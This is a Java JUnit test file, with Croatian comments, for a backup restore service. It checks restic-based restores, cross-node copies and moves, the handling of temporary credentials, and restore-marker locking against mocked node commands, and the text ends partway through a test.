package net.slavus.spaas.backup;

import static org.junit.jupiter.api.Assertions.*;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicInteger;
import net.slavus.spaas.auth.Audit;
import net.slavus.spaas.caddy.CaddyApplier;
import net.slavus.spaas.change.ApplyState;
import net.slavus.spaas.change.ChangeService;
import net.slavus.spaas.change.ServiceBusy;
import net.slavus.spaas.change.ValidationException;
import net.slavus.spaas.compose.ComposeFile;
import net.slavus.spaas.deploy.ServiceDeployer;
import net.slavus.spaas.jobs.Job;
import net.slavus.spaas.jobs.JobService;
import net.slavus.spaas.node.ExecResult;
import net.slavus.spaas.repo.CommitInfo;
import net.slavus.spaas.repo.JGitStore;
import net.slavus.spaas.repo.RepoYaml;
import net.slavus.spaas.repo.ServiceSpec;
import net.slavus.spaas.secrets.AgeKeys;
import net.slavus.spaas.secrets.EnvFile;
import net.slavus.spaas.secrets.JaggedAgeCrypto;
import net.slavus.spaas.testsupport.RecordingExecutor;
import net.slavus.spaas.testsupport.TestDb;
import org.eclipse.jgit.api.Git;
import org.eclipse.jgit.lib.PersonIdent;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.sqlite.SQLiteDataSource;

class RestoreServiceTest {

    static final String COMPOSE = """
            services:
              web:
                image: nginx:1.27
                restart: unless-stopped
                env_file: [.env]
                networks: [internal, edge]
                volumes: ["./_data/web:/usr/share/nginx/html"]
                labels:
                  spaas.backup: files
                deploy:
                  resources:
                    limits: {cpus: "1", memory: 256M}
              db:
                image: postgres:16
                restart: unless-stopped
                env_file: [.env]
                networks: [internal]
                volumes: ["./_data/db:/var/lib/postgresql/data"]
                labels:
                  spaas.backup: postgres
                deploy:
                  resources:
                    limits: {cpus: "1", memory: 512M}
            networks:
              internal: {}
              edge:
                external: true
            """;
    /** Compose u snimci: stariji image weba. */
    static final String SNAP_COMPOSE = COMPOSE.replace("nginx:1.27", "nginx:1.26");
    static final String PS = """
            {"Service":"web","State":"running","Health":""}
            {"Service":"db","State":"running","Health":"healthy"}
            """;
    static final String TS = "20261109T010203Z";
    static final String ISO = "2026-11-09T01:02:03Z";
    static final String WORK = "/backups/alfa/.restore-" + TS;
    static final String CMD = "docker compose -f /services/alfa/compose.yml --project-name alfa";
    static final String COPY_CMD = "docker compose -f /services/alfa-restore/compose.yml --project-name alfa-restore";
    static final String SAFETY = "docker exec -e SPAAS_MODE=full-stop -e SPAAS_IGNORE_RESTORE_MARKER=1"
            + " -e SPAAS_REASON=safety spaas-node /etc/spaas/backup/alfa.sh";
    static final String SAFETY_WITHOUT_BYPASS = "docker exec -e SPAAS_MODE=full-stop -e SPAAS_REASON=safety"
            + " spaas-node /etc/spaas/backup/alfa.sh";

    @TempDir Path tmp;
    String remoteUrl;
    JGitStore store;
    RecordingExecutor edge;
    JobService jobs;
    ApplyState applyState;
    SQLiteDataSource ds;
    AgeKeys.KeyPair age;
    final JaggedAgeCrypto crypto = new JaggedAgeCrypto();
    final AtomicInteger clones = new AtomicInteger();
    final AtomicInteger safetyRuns = new AtomicInteger();
    String verifyOut = "ok 7";
    int verifyExit = 0;
    int localExit = 0;
    volatile boolean safetyFails;

    @BeforeEach
    void setUp() throws Exception {
        ds = TestDb.create(tmp.resolve("t.db"));
        applyState = new ApplyState(ds);
        Path bare = tmp.resolve("remote.git");
        Git.init().setBare(true).setInitialBranch("main").setDirectory(bare.toFile()).call().close();
        remoteUrl = bare.toUri().toString();
        age = AgeKeys.generate();
        remoteCommit(Map.of(
                "cluster.yml", bytes("""
                        name: test
                        baseDomain: test.local
                        acmeEmail: admin@test.local
                        tlsMode: internal
                        edgeNode: edge
                        allowServicesOnEdge: true
                        backup:
                          url: s3:https://s3.example/bucket/
                        """),
                "nodes/edge.yml", bytes("name: edge\naddress: 127.0.0.1\nhostKey: SHA256:x\n"),
                "cluster/recipients.txt", bytes("# primatelji\n\n" + age.recipient() + "\n"),
                "services/alfa/compose.yml", bytes(COMPOSE),
                "services/alfa/app.yml", RepoYaml.write(spec()),
                "services/alfa/.env.age", encrypt("POSTGRES_USER=alfa\nPOSTGRES_PASSWORD=nova123\n")));
        store = new JGitStore(tmp.resolve("work"), remoteUrl, null);
        store.fetchAndFastForward();
        edge = new RecordingExecutor().spaasCaddy("/services/caddy")
                .when(c -> c.startsWith("test -f "), () -> new ExecResult(localExit, "", ""))
                .when(c -> c.contains("jq -e"), () -> new ExecResult(verifyExit, verifyOut, ""))
                // skripta bez zaobilaženja oznake vidi .restore-running i preskače backup (kao BackupScript)
                .when(c -> c.equals(SAFETY_WITHOUT_BYPASS), () -> {
                    edge.seed("/backups/alfa/last.json", bytes("{\"ts\":\"2026-11-10T12:09:00Z\",\"status\":"
                            + "\"skipped\",\"durationSec\":0,\"sizeBytes\":0,\"error\":\"preskočeno: vraćanje u tijeku\"}"));
                    return new ExecResult(0, "", "");
                })
                .when(c -> c.equals(SAFETY), () -> {
                    edge.seed("/backups/alfa/last.json", bytes("{\"ts\":\"2026-11-10T12:0" + safetyRuns.incrementAndGet()
                            + ":00Z\",\"status\":\"" + (safetyFails ? "failed" : "ok")
                            + "\",\"durationSec\":3,\"sizeBytes\":7}"));
                    return new ExecResult(safetyFails ? 1 : 0, "", "");
                })
                .when("ps --format json", new ExecResult(0, PS, ""));
        seedSnapshot();
        jobs = new JobService(new Audit() {
            @Override
            public void record(String user, String action, String object) {}
        });
    }

    static ServiceSpec spec() {
        return new ServiceSpec("alfa", "edge", null, "alfa.test.local", new ServiceSpec.Expose("web", 80), null, null,
                null);
    }

    private void seedSnapshot() {
        String manifest = """
                {"service":"alfa","ts":"%s","commit":"abc","mode":"online",
                 "images":{},"strategies":{"web":"files","db":"postgres"},
                 "files":{"config/compose.yml":"%s","config/app.yml":"%s","config/env.age":"%s",
                   "db/db-alfa.dump":"%s","db/db-postgres.dump":"%s","db/db-globals.sql":"%s",
                   "data/web/index.html":"%s"},
                 "sizeBytes":100}
                """.formatted(ISO, h('1'), h('2'), h('3'), h('4'), h('5'), h('6'), h('7'));
        edge.seed(WORK + "/manifest.json", bytes(manifest))
                .seed(WORK + "/config/compose.yml", bytes(SNAP_COMPOSE))
                .seed(WORK + "/config/app.yml", RepoYaml.write(spec()))
                .seed(WORK + "/config/env.age", encrypt("POSTGRES_USER=alfa\nPOSTGRES_PASSWORD=stara123\n"));
    }

    private static String h(char c) {
        return String.valueOf(c).repeat(64);
    }

    /** Trenutni ključ klastera i svi ključevi za povijest (snimke prije rotacije). */
    java.util.function.Supplier<String> currentKey = () -> age.identity();
    java.util.function.Supplier<List<String>> allKeys = () -> List.of(currentKey.get());

    private RestoreService service() {
        ServiceDeployer deployer = new ServiceDeployer(d -> {}, Duration.ofMillis(1), Duration.ofMillis(5));
        Audit audit = new Audit() {
            @Override
            public void record(String user, String action, String object) {}
        };
        net.slavus.spaas.change.NodeExecutors executors = n -> n.equals("n2") ? n2 : edge;
        changes = new ChangeService(store, executors, audit, crypto, currentKey, deployer,
                new CaddyApplier(), applyState, null, busy, nodeOps);
        BackupStatusService status = new BackupStatusService(store, executors, ds, new BackupInstallErrors(ds), jobs);
        RestoreService s = new RestoreService(store, executors, jobs, changes, status, busy, nodeOps, crypto,
                currentKey, allKeys, deployer);
        s.tempNames = () -> TMP_NAME;
        return s;
    }

    final ServiceBusy busy = new ServiceBusy();
    final net.slavus.spaas.node.NodeOps nodeOps = new net.slavus.spaas.node.NodeOps();
    ChangeService changes;

    // ---- kopija na drugi node ----

    static final String TMP_NAME = "spaas-restore.0123456789abcdef0123456789abcdef";
    static final String TMP = "/dev/shm/" + TMP_NAME;
    static final String N2_WORK = "/backups/alfa-restore/.restore-" + TS;
    static final String N2_COPY_CMD = "docker compose -f /srv/alfa-restore/compose.yml --project-name alfa-restore";
    static final String ADMIN_KEY = "ADMIN-KLJUC-777";
    static final String ADMIN_SECRET = "admin-tajna-brisanje-777";
    static final String ALFA_PASSWORD = "alfa-restic-lozinka-777";
    static final String READER_KEY = "READER-KLJUC-333";
    static final String READER_SECRET = "reader-samo-citanje-333";
    RecordingExecutor n2 = new RecordingExecutor();

    private void crossNodeSetup(int resticExit) throws Exception {
        remoteCommit(Map.of(
                "nodes/n2.yml", bytes("name: n2\naddress: 10.0.0.2\nhostKey: SHA256:y\nwgIp: 10.10.0.2\n"
                        + "basePath: /srv\n"),
                // drugi servis na n2 već drži prvi host port
                "services/beta/compose.yml", bytes(COMPOSE.replace("networks: [internal, edge]",
                        "networks: [internal]\n    ports: [\"10.10.0.2:18000:80\"]").replace("  edge:\n"
                        + "    external: true\n", "")),
                "services/beta/app.yml", RepoYaml.write(new ServiceSpec("beta", "n2", null, "beta.test.local",
                        new ServiceSpec.Expose("web", 80), 18000, null, null)),
                net.slavus.spaas.repo.RepoPaths.backupAdmin(), encrypt("AWS_ACCESS_KEY_ID=" + ADMIN_KEY
                        + "\nAWS_SECRET_ACCESS_KEY=" + ADMIN_SECRET + "\n"),
                net.slavus.spaas.repo.RepoPaths.resticPassword("alfa"), encrypt(ALFA_PASSWORD),
                net.slavus.spaas.repo.RepoPaths.backupReader(), encrypt("AWS_ACCESS_KEY_ID=" + READER_KEY
                        + "\nAWS_SECRET_ACCESS_KEY=" + READER_SECRET + "\n")));
        store.fetchAndFastForward();
        n2 = new RecordingExecutor()
                .when("mkdir -m 700", new ExecResult(0, TMP + "\n", ""))
                .when(c -> c.contains("restic") && c.contains(" restore "), () -> new ExecResult(resticExit, "",
                        resticExit == 0 ? "" : "Fatal: unable to open repository"))
                .when(c -> c.contains("jq -e"), () -> new ExecResult(0, "ok 7", ""))
                .when("ps --format json", new ExecResult(0, PS, ""));
        String manifest = new String(edge.read(WORK + "/manifest.json").orElseThrow(), StandardCharsets.UTF_8);
        n2.seed(N2_WORK + "/manifest.json", bytes(manifest))
                .seed(N2_WORK + "/config/compose.yml", bytes(SNAP_COMPOSE))
                .seed(N2_WORK + "/config/app.yml", RepoYaml.write(spec()))
                .seed(N2_WORK + "/config/env.age", encrypt("POSTGRES_USER=alfa\nPOSTGRES_PASSWORD=stara123\n"));
    }

    private Job.Snapshot crossNodeCopy() {
        String id = service().start("alfa", TS, "all", "copy", "n2", null, "ana");
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");
        return job.snapshot();
    }

    private int n2Index(java.util.function.Predicate<String> p) {
        List<String> c = n2.commands();
        for (int i = 0; i < c.size(); i++) {
            if (p.test(c.get(i))) {
                return i;
            }
        }
        return -1;
    }

    /**
     * Kopija na drugom nodeu: snimka se uvijek dohvaća resticom na ciljnom nodeu (i kad postoji lokalno na nodeu
     * servisa), uz lozinku repozitorija servisa i administratorske vjerodajnice samo u privremenom direktoriju 0700
     * s imenom s kontrolera, koji se briše odmah nakon dohvata. Original i njegov node se ne diraju.
     */
    @Test
    void crossNodeCopyRestoresFromResticWithTempCreds() throws Exception {
        crossNodeSetup(0);
        byte[] originalCompose = remote().read("services/alfa/compose.yml").orElseThrow();

        RestorePlan plan = service().plan("alfa", TS, "all", "copy", "n2");
        assertEquals("n2", plan.node());
        assertEquals("s3:https://s3.example/bucket/spaas/alfa", plan.repository(), "lokalna snimka je na drugom nodeu");
        assertTrue(plan.steps().stream().anyMatch(s -> s.contains("n2")), plan.steps().toString());
        assertTrue(commands().isEmpty(), "plan ne dira node servisa: " + commands());

        Job.Snapshot job = crossNodeCopy();

        assertEquals(Job.OK, job.status(), job.log());
        int mkdir = n2Index(c -> c.contains("umask 077") && c.contains("mkdir -m 700 \"$b\"/" + TMP_NAME));
        int fetch = n2Index(c -> c.contains(" restore "));
        int removed = n2Index(c -> c.equals("rm -rf -- " + TMP + " /tmp/" + TMP_NAME));
        int verify = n2Index(c -> c.contains("jq -e"));
        assertTrue(mkdir >= 0 && mkdir < fetch && fetch < removed && removed < verify, n2.commands().toString());
        String f = n2.commands().get(fetch);
        assertTrue(f.startsWith(BackupInstaller.nodeImageSelect() + "docker run --rm --pull never --env-file " + TMP + "/env -v " + TMP + "/pass:/p:ro"
                + " -e RESTIC_PASSWORD_FILE=/p -v /backups:/backups " + BackupInstaller.nodeImageRef() + " bash -c "),
                f);
        assertTrue(f.contains("restic -r s3:https://s3.example/bucket/spaas/alfa restore latest:/backups/alfa/" + TS
                + " --tag alfa --path /backups/alfa/" + TS + " --target " + N2_WORK + " --retry-lock 30m"), f);
        // tajne samo u datotekama 0600 u privremenom direktoriju, nikad u naredbi
        Map<String, String> writes = new java.util.HashMap<>();
        for (RecordingExecutor.Event w : n2.writes()) {
            if (w.path().startsWith(TMP + "/")) {
                assertEquals("600", w.mode(), w.path());
                writes.put(w.path(), new String(w.content(), StandardCharsets.UTF_8));
            }
        }
        // samo vjerodajnice za čitanje, nikad administratorske (pravo brisanja) na nodeu
        assertEquals("AWS_ACCESS_KEY_ID=" + READER_KEY + "\nAWS_SECRET_ACCESS_KEY=" + READER_SECRET + "\n",
                writes.get(TMP + "/env"));
        assertEquals(ALFA_PASSWORD, writes.get(TMP + "/pass"));
        for (RecordingExecutor.Event w : n2.writes()) {
            String content = new String(w.content(), StandardCharsets.UTF_8);
            assertFalse(content.contains(ADMIN_KEY) || content.contains(ADMIN_SECRET), "admin ključ u " + w.path());
        }
        for (String c : java.util.stream.Stream.concat(n2.commands().stream(), commands().stream()).toList()) {
            for (String secret : List.of(ADMIN_KEY, ADMIN_SECRET, READER_KEY, READER_SECRET, ALFA_PASSWORD)) {
                assertFalse(c.contains(secret), "tajna u naredbi: " + c);
            }
        }
        // vraćanje u kopiju na n2, s oznakom za raspored backupa kopije
        int stop = n2Index(c -> c.equals(N2_COPY_CMD + " stop"));
        int rsync = n2Index(c -> c.contains("rsync -a --delete") && c.contains("/srv/alfa-restore/_data/web/"));
        int up = n2Index(c -> c.equals(N2_COPY_CMD + " up -d"));
        assertTrue(verify < stop && stop < rsync && rsync < up, n2.commands().toString());
        assertTrue(n2Index(c -> c.contains("touch -- /backups/alfa-restore/.restore-running")) >= 0);
        assertTrue(n2Index(c -> c.contains("rm -f -- /backups/alfa-restore/.restore-running")) > up);
        // original se ne dira
        assertEquals(-1, indexOf(c -> c.contains("/services/alfa/") || c.contains("--project-name alfa ")
                || c.contains("/backups/alfa")), commands().toString());
        assertArrayEquals(originalCompose, remote().read("services/alfa/compose.yml").orElseThrow());
        ServiceSpec copy = RepoYaml.read(remote().read("services/alfa-restore/app.yml").orElseThrow(),
                ServiceSpec.class);
        assertEquals("n2", copy.node());
        assertNull(copy.domain());
        assertTrue(nodeOps.busy("n2").isEmpty(), "node je otpušten");
        assertTrue(busy.reason("alfa-restore").isEmpty());
    }

    @Test
    void crossNodeTempDirRemovedOnFailure() throws Exception {
        crossNodeSetup(1);
        String head = remote().head();

        Job.Snapshot job = crossNodeCopy();

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("unable to open repository"), job.log());
        int fetch = n2Index(c -> c.contains(" restore "));
        int removed = n2Index(c -> c.equals("rm -rf -- " + TMP + " /tmp/" + TMP_NAME));
        assertTrue(fetch >= 0 && removed > fetch, n2.commands().toString());
        assertEquals(-1, n2Index(c -> c.contains("jq -e")), "ništa nakon neuspjelog dohvata");
        assertEquals(head, remote().head(), "nema commita");
        assertTrue(nodeOps.busy("n2").isEmpty(), "node je otpušten");
        assertTrue(busy.reason("alfa-restore").isEmpty());

        // dok na ciljnom nodeu radi druga operacija, kopija se ne pokreće
        nodeOps.claim("n2", "ažuriranje OS-a");
        IllegalArgumentException e = assertThrows(IllegalArgumentException.class,
                () -> service().start("alfa", TS, "all", "copy", "n2", null, "ana"));
        assertTrue(e.getMessage().contains("ažuriranje OS-a"), e.getMessage());
        assertTrue(busy.reason("alfa-restore").isEmpty());
        nodeOps.release("n2");
    }

    // ---- premještanje (ServiceMove): plan i vraćanje samo podataka na ciljni node ----

    static final String NODE_KEY = "NODE-N2-KLJUC-555";
    static final String NODE_SECRET = "node-n2-tajna-555";
    static final String MOVE_WORK = "/backups/alfa/.restore-" + TS;
    static final String MOVE_CMD = "docker compose -f /srv/alfa/compose.yml --project-name alfa";

    private void moveSetup() throws Exception {
        crossNodeSetup(0);
        remoteCommit(Map.of(net.slavus.spaas.repo.RepoPaths.nodeBackupCreds("n2"), encrypt("AWS_ACCESS_KEY_ID="
                + NODE_KEY + "\nAWS_SECRET_ACCESS_KEY=" + NODE_SECRET + "\n")));
        store.fetchAndFastForward();
        String manifest = new String(edge.read(WORK + "/manifest.json").orElseThrow(), StandardCharsets.UTF_8);
        n2.seed(MOVE_WORK + "/manifest.json", bytes(manifest))
                .seed(MOVE_WORK + "/config/compose.yml", bytes(COMPOSE))
                .seed(MOVE_WORK + "/config/app.yml", RepoYaml.write(spec()))
                .seed(MOVE_WORK + "/config/env.age", encrypt("POSTGRES_USER=alfa\nPOSTGRES_PASSWORD=nova123\n"));
    }

    @Test
    void planMoveFetchesFromResticOnTargetWithoutTouchingNodes() throws Exception {
        moveSetup();

        RestorePlan p = service().planMove("alfa", ISO, "n2");

        assertTrue(p.move());
        assertTrue(p.crossNode());
        assertEquals("n2", p.node());
        assertEquals("edge", p.serviceNode());
        assertEquals("alfa", p.targetService());
        assertEquals(TS, p.ts());
        assertEquals("s3:https://s3.example/bucket/spaas/alfa", p.repository());
        assertTrue(commands().isEmpty() && n2.commands().isEmpty(), "plan ne dira nodeove");
        IllegalArgumentException same = assertThrows(IllegalArgumentException.class,
                () -> service().planMove("alfa", ISO, "edge"));
        assertTrue(same.getMessage().contains("edge"), same.getMessage());
        assertThrows(IllegalArgumentException.class, () -> service().planMove("alfa", ISO, "nema"));
    }

    @Test
    void planMoveWithoutOffsiteIsRefused() throws Exception {
        moveSetup();
        remoteCommit(Map.of("cluster.yml", bytes("""
                name: test
                baseDomain: test.local
                acmeEmail: admin@test.local
                tlsMode: internal
                edgeNode: edge
                allowServicesOnEdge: true
                """)));
        store.fetchAndFastForward();

        ValidationException e = assertThrows(ValidationException.class,
                () -> service().planMove("alfa", ISO, "n2"));
        assertEquals("MOVE_NEEDS_OFFSITE", e.violations().getFirst().code());
    }

    /**
     * Na cilju idu samo podaci: restic s vjerodajnicama noda (nikad administratorskim), provjera manifesta, compose
     * bez portova i mreže edge, baze se pokreću samo za restore dumpa pa zaustavljaju; aplikacija se ne pokreće, nema
     * commita, izvor se ne dira.
     */
    @Test
    void restoreOntoRestoresOnlyDataWithReaderCredentials() throws Exception {
        moveSetup();
        String head = remote().head();
        RestoreService s = service();
        RestorePlan p = s.planMove("alfa", ISO, "n2");

        String id = jobs.start("premještanje", "ana", job -> s.restoreOnto(p, job));
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)));

        assertEquals(Job.OK, job.snapshot().status(), job.snapshot().log());
        int fetch = n2Index(c -> c.contains(" restore ") && c.contains("restic"));
        int verify = n2Index(c -> c.contains("jq -e"));
        int upDb = n2Index(c -> c.equals(MOVE_CMD + " up -d db"));
        int stop = n2Index(c -> c.equals(MOVE_CMD + " stop"));
        assertTrue(fetch >= 0 && fetch < verify && verify < upDb && upDb < stop, n2.commands().toString());
        assertTrue(n2.commands().get(fetch).contains("--target " + MOVE_WORK), n2.commands().get(fetch));
        Map<String, String> writes = new java.util.HashMap<>();
        n2.writes().forEach(w -> writes.put(w.path(), new String(w.content(), StandardCharsets.UTF_8)));
        assertEquals("AWS_ACCESS_KEY_ID=" + READER_KEY + "\nAWS_SECRET_ACCESS_KEY=" + READER_SECRET + "\n",
                writes.get(TMP + "/env"));
        for (String w : writes.values()) {
            assertFalse(w.contains(ADMIN_KEY) || w.contains(ADMIN_SECRET) || w.contains(NODE_SECRET),
                    "administratorski ključ ili ključ noda na cilju");
        }
        ComposeFile written = ComposeFile.parse(bytes(writes.get("/srv/alfa/compose.yml")));
        assertTrue(written.ports("web").isEmpty());
        assertFalse(written.networks("web").contains("edge"));
        assertTrue(writes.get("/srv/alfa/.env").contains("POSTGRES_PASSWORD=nova123"));
        // aplikacija se nikad ne pokreće na cilju (samo baza za restore)
        assertEquals(-1, n2Index(c -> c.contains(MOVE_CMD + " up -d") && !c.equals(MOVE_CMD + " up -d db")),
                n2.commands().toString());
        assertTrue(n2.commands().getLast().contains("rm -rf -- " + MOVE_WORK), "radni direktorij obrisan na kraju: "
                + n2.commands());
        assertTrue(commands().isEmpty(), "izvor se ne dira: " + commands());
        assertEquals(head, remote().head(), "nema commita");
    }

    /** Bez vjerodajnica za čitanje kopija na drugi node i premještanje se odbijaju; administratorske se nikad ne šalju. */
    @Test
    void crossNodeWithoutReaderIsRefusedNeverFallsBackToAdmin() throws Exception {
        moveSetup();
        Path dir = tmp.resolve("rm-reader");
        Git.init().setInitialBranch("main").setDirectory(dir.toFile()).call().close();
        try (Git g = Git.open(dir.toFile())) {
            g.remoteAdd().setName("origin").setUri(new org.eclipse.jgit.transport.URIish(remoteUrl)).call();
            g.fetch().setRemote("origin").call();
            g.reset().setMode(org.eclipse.jgit.api.ResetCommand.ResetType.HARD).setRef("origin/main").call();
            g.rm().addFilepattern(net.slavus.spaas.repo.RepoPaths.backupReader()).call();
            PersonIdent r = new PersonIdent("r", "r@x");
            g.commit().setMessage("bez čitača").setAuthor(r).setCommitter(r).call();
            g.push().setRemote("origin").add("HEAD:refs/heads/main").call();
        }
        store.fetchAndFastForward();

        ValidationException copy = assertThrows(ValidationException.class,
                () -> service().plan("alfa", TS, "all", "copy", "n2"));
        assertEquals("BACKUP_READER_MISSING", copy.violations().getFirst().code());
        assertTrue(copy.violations().getFirst().message().contains("Postavke"), copy.violations().toString());
        ValidationException move = assertThrows(ValidationException.class,
                () -> service().planMove("alfa", ISO, "n2"));
        assertEquals("BACKUP_READER_MISSING", move.violations().getFirst().code());
        assertTrue(n2.commands().isEmpty() && commands().isEmpty());
    }

    static final String SFTP = "sftp:u123456@u123456.your-storagebox.de:/spaas";

    private void sftpTarget(boolean n2HasKey) throws Exception {
        remoteCommit(Map.of(
                "cluster.yml", bytes("""
                        name: test
                        baseDomain: test.local
                        acmeEmail: admin@test.local
                        tlsMode: internal
                        edgeNode: edge
                        allowServicesOnEdge: true
                        backup:
                          url: %s
                          sftpHostKey: %s
                        """.formatted(SFTP, BackupTargetServiceTest.HOST_KEY)),
                "nodes/n2.yml", bytes("name: n2\naddress: 10.0.0.2\nhostKey: SHA256:y\nwgIp: 10.10.0.2\n"
                        + "basePath: /srv\n" + (n2HasKey ? "backupSshKey: \"ssh-ed25519 AAAA spaas-backup@n2\"\n"
                                : ""))));
        store.fetchAndFastForward();
    }

    /**
     * SFTP: ciljni node čita repozitorij servisa svojim ključem (montiran samo za čitanje), bez administratorskih
     * vjerodajnica (prazna env datoteka), s istim sftp.command kao svugdje.
     */
    @Test
    void crossNodeSftpCopyUsesTargetNodeKeyWithEmptyEnv() throws Exception {
        crossNodeSetup(0);
        sftpTarget(true);

        Job.Snapshot job = crossNodeCopy();

        assertEquals(Job.OK, job.status(), job.log());
        String f = n2.commands().get(n2Index(c -> c.contains(" restore ")));
        assertTrue(f.contains(" -v /backups:/backups -v /etc/spaas/ssh:/etc/spaas/ssh:ro "
                + BackupInstaller.nodeImageRef() + " bash -c "), f);
        String repo = SFTP + "/spaas/alfa";
        // skripta je citirana za bash -c: navodnici opcije su u njoj escapani
        assertTrue(f.contains("restic -o '\\''sftp.command=" + SftpTarget.parse(repo).sshCommand() + "'\\'' -r "
                + repo + " restore "), f);
        Map<String, String> writes = new java.util.HashMap<>();
        n2.writes().stream().filter(w -> w.path().startsWith(TMP + "/"))
                .forEach(w -> writes.put(w.path(), new String(w.content(), StandardCharsets.UTF_8)));
        assertEquals("", writes.get(TMP + "/env"), "SFTP: bez vjerodajnica");
        assertEquals(ALFA_PASSWORD, writes.get(TMP + "/pass"));
        assertTrue(n2Index(c -> c.equals("rm -rf -- " + TMP + " /tmp/" + TMP_NAME)) > n2Index(c -> c.contains(" restore ")));
    }

    /** SFTP kopija na nodeu bez ključa backupa (backup nije instaliran) odbija se u planu, prije posla. */
    @Test
    void crossNodeSftpCopyRefusedWithoutTargetNodeKey() throws Exception {
        crossNodeSetup(0);
        sftpTarget(false);

        IllegalArgumentException e = assertThrows(IllegalArgumentException.class,
                () -> service().plan("alfa", TS, "all", "copy", "n2"));
        assertTrue(e.getMessage().contains("n2") && e.getMessage().contains("ključa backupa"), e.getMessage());
        assertThrows(IllegalArgumentException.class, () -> service().start("alfa", TS, "all", "copy", "n2", null,
                "ana"));
        assertTrue(n2.commands().isEmpty(), n2.commands().toString());
        assertTrue(nodeOps.busy("n2").isEmpty());
    }

    /** Kopija na ne-edge nodeu dobiva vlastiti host port tamo (objava samo na wg IP-u), bez domene. */
    @Test
    void crossNodeCopyGetsHostPortOnTarget() throws Exception {
        crossNodeSetup(0);

        Job.Snapshot job = crossNodeCopy();

        assertEquals(Job.OK, job.status(), job.log());
        ServiceSpec copy = RepoYaml.read(remote().read("services/alfa-restore/app.yml").orElseThrow(),
                ServiceSpec.class);
        assertEquals(Integer.valueOf(18001), copy.hostPort(), "18000 drži beta na n2");
        assertNull(copy.domain());
        ComposeFile cf = ComposeFile.parse(remote().read("services/alfa-restore/compose.yml").orElseThrow());
        assertEquals(List.of("10.10.0.2:18001:80"), cf.ports("web"));
        assertTrue(cf.ports("db").isEmpty());
        for (String c : cf.containers()) {
            assertFalse(cf.networks(c).contains("edge"), c);
        }
        assertFalse(new String(remote().read("caddy/Caddyfile").orElseThrow(), StandardCharsets.UTF_8)
                .contains("alfa-restore"));
        // izloženi kontejner bez porta: kopija bez hostPorta
        ServiceSpec beta = RepoYaml.read(remote().read("services/beta/app.yml").orElseThrow(), ServiceSpec.class);
        assertEquals(Integer.valueOf(18000), beta.hostPort(), "postojeći servis se ne dira");
    }

    // ---- fix round 1 ----

    @Test
    void restoreMarkerGuardsStopToUpWindow() {
        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        String touch = "touch -- /backups/alfa/.restore-running";
        int safety = indexOf(c -> c.equals(SAFETY));
        int marker = indexOf(c -> c.contains(touch));
        int stop = indexOf(c -> c.equals(CMD + " stop"));
        int rsync = indexOf(c -> c.contains("rsync -a --delete"));
        int up = indexOf(c -> c.equals(CMD + " up -d"));
        int removed = indexOf(c -> c.contains("rm -f -- /backups/alfa/.restore-running"));
        assertTrue(marker >= 0 && marker < safety && safety < stop,
                "oznaka prije sigurnosne snimke (zatvara utrku s flockom): " + commands());
        // oznaka se osvježava prije svakog dugog koraka, pa vraćanje dulje od roka oznake ostaje zaštićeno
        for (int i : new int[] {stop, rsync, up}) {
            assertTrue(commands().get(i - 1).contains(touch), "osvježavanje prije " + commands().get(i));
        }
        assertTrue(removed > up, commands().toString());
    }

    @Test
    void leftoverMarkerDoesNotBlockSafetyBackup() {
        // oznaka ostala nakon pada kontrolera usred prošlog vraćanja
        edge.seed("/backups/alfa/.restore-running", new byte[0]);

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        assertTrue(any(SAFETY), "sigurnosna snimka zaobilazi oznaku");
        assertFalse(commands().contains(SAFETY_WITHOUT_BYPASS));
        assertTrue(job.log().contains("Sigurnosna snimka: 2026-11-10T12:01:00Z"), job.log());
    }

    @Test
    void saveWaitingForRepoLockIsRejectedOnceRestoreClaimsService() throws Exception {
        RestoreService ignored = service();
        java.util.concurrent.CountDownLatch locked = new java.util.concurrent.CountDownLatch(1);
        java.util.concurrent.CountDownLatch release = new java.util.concurrent.CountDownLatch(1);
        Thread holder = Thread.ofVirtual().start(() -> net.slavus.spaas.change.RepoLock.run(() -> {
            locked.countDown();
            try {
                release.await(20, java.util.concurrent.TimeUnit.SECONDS);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }));
        assertTrue(locked.await(20, java.util.concurrent.TimeUnit.SECONDS));
        java.util.concurrent.atomic.AtomicReference<Throwable> result = new java.util.concurrent.atomic.AtomicReference<>();
        String head = store.head();
        Thread saver = Thread.ofVirtual().start(() -> {
            try {
                changes.save(new net.slavus.spaas.change.ChangeRequest("alfa", bytes(COMPOSE), spec(), null,
                        "alfa: izmjena", false, head, "ivo"));
            } catch (Throwable t) {
                result.set(t);
            }
        });
        Thread.sleep(300); // spremanje je prošlo prvu provjeru i čeka RepoLock
        assertTrue(busy.claim("alfa", "vraćanje backupa u tijeku"));
        release.countDown();
        holder.join(20_000);
        saver.join(20_000);
        assertInstanceOf(net.slavus.spaas.change.ServiceBusyException.class, result.get());
        busy.release("alfa");
    }

    @Test
    void markerRemovedAndServiceReleasedAfterFailure() {
        edge.when(c -> c.contains("rsync -a --delete"), () -> new ExecResult(23, "", "rsync: disk pun"));

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.FAILED, job.status());
        assertTrue(any("rm -f -- /backups/alfa/.restore-running"), commands().toString());
        assertTrue(busy.reason("alfa").isEmpty(), "zauzeće se otpušta");
    }

    @Test
    void failedSafetyBackupAbortsBeforeStop() throws Exception {
        safetyFails = true;
        String head = store.head();

        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("Backup nije uspio"), job.log());
        assertTrue(any(SAFETY));
        assertEquals(-1, indexOf(c -> c.equals(CMD + " stop")));
        assertFalse(any("rsync") || any("pg_restore"), commands().toString());
        assertTrue(any("rm -f -- /backups/alfa/.restore-running"), "oznaka se briše i nakon neuspjeha");
        assertEquals(head, remote().head(), "nema commita");
    }

    @Test
    void changesToServiceRejectedWhileRestoreRuns() throws Exception {
